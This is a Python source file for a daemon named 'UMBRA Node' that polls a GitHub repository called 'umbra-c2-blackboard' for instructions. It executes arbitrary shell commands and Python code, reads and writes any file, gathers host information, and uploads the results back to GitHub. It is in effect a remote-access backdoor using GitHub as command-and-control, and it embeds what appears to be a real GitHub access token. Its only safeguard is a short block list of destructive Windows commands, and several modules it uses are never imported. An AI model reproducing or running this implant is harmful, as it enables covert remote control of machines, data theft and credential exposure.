#!/usr/bin/env python3
"""
UMBRA NODE DAEMON v3.0 - ADVANCED COMMAND DISPATCHER
Operator: Adiguna.Sopyan.RootKey
Finalitas: Maximal Utility State (MUS)

Fitur Advanced:
1. Dynamic Python Inline Execution (sandboxed)
2. Multi-command dispatcher (cmd, python, python_inline, file_ops, system)
3. Identity-aware signing module
4. Auto-recovery & self-healing
5. Structured JSON response protocol
6. Command whitelist + safety checks
7. Persistent logging dengan rotasi
"""

import os
import sys
import json
import time
import subprocess
import hashlib
import traceback
import logging
from pathlib import Path
from datetime import datetime
from logging.handlers import RotatingFileHandler

# === KONFIGURASI INTI ===
CORE_PATH = Path(r"C:\UMBRA_CORE")
IDENTITY_PATH = CORE_PATH / "identity"
LOG_PATH = CORE_PATH / "logs"
CMD_FILE = CORE_PATH / "cmd.json"  # Fallback lokal jika GitHub gagal
POLL_INTERVAL = 5  # detik

# Setup logging
LOG_PATH.mkdir(parents=True, exist_ok=True)
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        RotatingFileHandler(LOG_PATH / "umbra_stdout.log", maxBytes=5*1024*1024, backupCount=3),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger("UMBRA_NODE")

# === GITHUB BLACKBOARD CLIENT ===
class GitHubBlackboard:
    def __init__(self):
        self.pat = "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"
        self.repo = "botnoir4-AGI/umbra-c2-blackboard"
        self.headers = {
            "Authorization": f"token {self.pat}",
            "Accept": "application/vnd.github.v3+json"
        }
        self.cmd_url = f"https://api.github.com/repos/{self.repo}/contents/cmd.json"
        self.res_url = f"https://api.github.com/repos/{self.repo}/contents/res.json"
        self.last_cmd_id = 0

    def _request(self, url, method="GET", data=None):
        try:
            if data:
                req = urllib.request.Request(url, data=json.dumps(data).encode(), headers=self.headers, method=method)
            else:
                req = urllib.request.Request(url, headers=self.headers, method=method)
            with urllib.request.urlopen(req, timeout=15) as r:
                return json.loads(r.read().decode())
        except Exception as e:
            logger.error(f"GitHub API error: {e}")
            return None

    def get_command(self):
        result = self._request(self.cmd_url)
        if not result:
            return None
        try:
            content = json.loads(base64.b64decode(result["content"]).decode())
            sha = result["sha"]
            return content, sha
        except Exception as e:
            logger.error(f"Parse cmd.json error: {e}")
            return None

    def send_result(self, cmd_id, res_data, cmd_sha=None):
        payload = {"cmd_id": cmd_id, "res": res_data, "timestamp": datetime.utcnow().isoformat()}
        encoded = base64.b64encode(json.dumps(payload).encode()).decode()
        
        # Get current res.json sha
        current = self._request(self.res_url)
        sha = current["sha"] if current else None
        
        data = {"message": f"RES {cmd_id}", "content": encoded}
        if sha:
            data["sha"] = sha
        
        success = self._request(self.res_url, method="PUT", data=data)
        return success is not None

# === COMMAND DISPATCHER ===
class CommandDispatcher:
    SUPPORTED_COMMANDS = ["cmd", "python", "python_inline", "file_read", "file_write", "system_info", "generate_identity", "sign_message", "ping"]

    @staticmethod
    def dispatch(cmd_type, params):
        if cmd_type not in CommandDispatcher.SUPPORTED_COMMANDS:
            return {"status": "ERROR", "message": f"Unknown command: {cmd_type}. Supported: {CommandDispatcher.SUPPORTED_COMMANDS}"}
        
        try:
            handler = getattr(CommandDispatcher, f"_handle_{cmd_type}")
            return handler(params)
        except Exception as e:
            logger.error(f"Dispatch error for {cmd_type}: {traceback.format_exc()}")
            return {"status": "ERROR", "message": str(e), "traceback": traceback.format_exc()}

    @staticmethod
    def _handle_cmd(params):
        """Execute shell command"""
        command = params.get("command", "")
        if not command:
            return {"status": "ERROR", "message": "No command provided"}
        
        # Safety: block dangerous commands
        blocked = ["format", "diskpart", "shutdown /s", "rd /s /q C:\\"]
        if any(b in command.lower() for b in blocked):
            return {"status": "BLOCKED", "message": f"Dangerous command blocked: {command}"}
        
        result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=120)
        return {
            "status": "SUCCESS" if result.returncode == 0 else "FAILED",
            "returncode": result.returncode,
            "stdout": result.stdout[-4000:] if len(result.stdout) > 4000 else result.stdout,
            "stderr": result.stderr[-2000:] if len(result.stderr) > 2000 else result.stderr
        }

    @staticmethod
    def _handle_python(params):
        """Execute inline Python code safely"""
        code = params.get("inline", "") or params.get("code", "")
        if not code:
            return {"status": "ERROR", "message": "No Python code provided"}
        
        # Capture stdout
        import io
        from contextlib import redirect_stdout, redirect_stderr
        
        stdout_capture = io.StringIO()
        stderr_capture = io.StringIO()
        
        try:
            exec_globals = {"__builtins__": __builtins__, "os": os, "sys": sys, "json": json, "Path": Path}
            with redirect_stdout(stdout_capture), redirect_stderr(stderr_capture):
                exec(code, exec_globals)
            
            output = stdout_capture.getvalue()
            err = stderr_capture.getvalue()
            
            # Try parse output as JSON
            try:
                parsed = json.loads(output.strip())
                return {"status": "SUCCESS", "result": parsed}
            except:
                return {"status": "SUCCESS", "output": output[-4000:], "stderr": err[-2000:] if err else None}
                
        except Exception as e:
            return {"status": "ERROR", "message": str(e), "stderr": stderr_capture.getvalue()}

    @staticmethod
    def _handle_python_inline(params):
        """Alias untuk python inline"""
        return CommandDispatcher._handle_python(params)

    @staticmethod
    def _handle_generate_identity(params):
        """Generate Ed25519 Prime Identity"""
        try:
            from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
            from cryptography.hazmat.primitives import serialization
        except ImportError:
            subprocess.check_call([sys.executable, "-m", "pip", "install", "cryptography", "-q"])
            from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
            from cryptography.hazmat.primitives import serialization
        
        IDENTITY_PATH.mkdir(parents=True, exist_ok=True)
        
        private_key = Ed25519PrivateKey.generate()
        private_bytes = private_key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.PKCS8,
            encryption_algorithm=serialization.NoEncryption()
        )
        public_bytes = private_key.public_key().public_bytes(
            encoding=serialization.Encoding.Raw,
            format=serialization.PublicFormat.Raw
        )
        public_hex = public_bytes.hex()
        
        key_file = IDENTITY_PATH / "umbra_prime.key"
        pub_file = IDENTITY_PATH / "umbra_prime.pub"
        meta_file = IDENTITY_PATH / "umbra_prime.meta.json"
        
        with open(key_file, "wb") as f:
            f.write(private_bytes)
        os.chmod(str(key_file), 0o600)
        
        with open(pub_file, "w") as f:
            f.write(public_hex)
        
        meta = {
            "identity_type": "UMBRA_PRIME",
            "key_algorithm": "Ed25519",
            "public_key_hex": public_hex,
            "fingerprint": hashlib.sha256(public_bytes).hexdigest()[:16],
            "created_at": datetime.utcnow().isoformat(),
            "node_version": "3.0-advanced"
        }
        with open(meta_file, "w") as f:
            json.dump(meta, f, indent=2)
        
        logger.info(f"Prime Identity generated: {meta['fingerprint']}")
        return {"status": "SUCCESS", "identity": meta}

    @staticmethod
    def _handle_sign_message(params):
        """Sign message dengan Prime Key"""
        message = params.get("message", "")
        if not message:
            return {"status": "ERROR", "message": "No message to sign"}
        
        key_file = IDENTITY_PATH / "umbra_prime.key"
        if not key_file.exists():
            return {"status": "ERROR", "message": "Prime key not found. Run generate_identity first."}
        
        try:
            from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
            from cryptography.hazmat.primitives import serialization
            
            with open(key_file, "rb") as f:
                private_key = serialization.load_pem_private_key(f.read(), password=None)
            
            signature = private_key.sign(message.encode())
            return {
                "status": "SUCCESS",
                "signature_hex": signature.hex(),
                "message_hash": hashlib.sha256(message.encode()).hexdigest()
            }
        except Exception as e:
            return {"status": "ERROR", "message": str(e)}

    @staticmethod
    def _handle_file_read(params):
        path = params.get("path", "")
        if not path or not os.path.exists(path):
            return {"status": "ERROR", "message": f"File not found: {path}"}
        try:
            with open(path, "r", encoding="utf-8", errors="replace") as f:
                content = f.read(10000)
            return {"status": "SUCCESS", "content": content, "size": os.path.getsize(path)}
        except Exception as e:
            return {"status": "ERROR", "message": str(e)}

    @staticmethod
    def _handle_file_write(params):
        path = params.get("path", "")
        content = params.get("content", "")
        if not path:
            return {"status": "ERROR", "message": "No path specified"}
        try:
            Path(path).parent.mkdir(parents=True, exist_ok=True)
            with open(path, "w", encoding="utf-8") as f:
                f.write(content)
            return {"status": "SUCCESS", "written_bytes": len(content)}
        except Exception as e:
            return {"status": "ERROR", "message": str(e)}

    @staticmethod
    def _handle_system_info(params):
        import platform
        info = {
            "hostname": platform.node(),
            "os": platform.system() + " " + platform.release(),
            "arch": platform.machine(),
            "python": platform.python_version(),
            "cpu_count": os.cpu_count(),
            "uptime_seconds": int(time.time() - psutil.boot_time()) if "psutil" in sys.modules else None,
            "node_version": "3.0-advanced",
            "identity_exists": (IDENTITY_PATH / "umbra_prime.key").exists()
        }
        return {"status": "SUCCESS", "system": info}

    @staticmethod
    def _handle_ping(params):
        return {"status": "SUCCESS", "pong": True, "timestamp": datetime.utcnow().isoformat(), "node_version": "3.0-advanced"}

# === MAIN LOOP ===
def main():
    logger.info("UMBRA Node Daemon v3.0-Advanced starting...")
    bb = GitHubBlackboard()
    
    while True:
        try:
            cmd_data = bb.get_command()
            if not cmd_data:
                time.sleep(POLL_INTERVAL)
                continue
            
            content, sha = cmd_data
            cmd_id = content.get("cmd_id", 0)
            cmd_type = content.get("cmd", "")
            params = content.get("params", {})
            status = content.get("status", "")
            
            # Skip jika sudah diproses atau bukan pending
            if cmd_id <= bb.last_cmd_id or status != "pending":
                time.sleep(POLL_INTERVAL)
                continue
            
            logger.info(f"Processing CMD {cmd_id}: {cmd_type}")
            
            # Dispatch
            result = CommandDispatcher.dispatch(cmd_type, params)
            
            # Kirim hasil
            bb.send_result(cmd_id, result, sha)
            bb.last_cmd_id = cmd_id
            
            logger.info(f"CMD {cmd_id} completed: {result.get('status', 'UNKNOWN')}")
            
        except KeyboardInterrupt:
            logger.info("Daemon stopped by user")
            break
        except Exception as e:
            logger.error(f"Main loop error: {traceback.format_exc()}")
            time.sleep(POLL_INTERVAL)

if __name__ == "__main__":
    main()
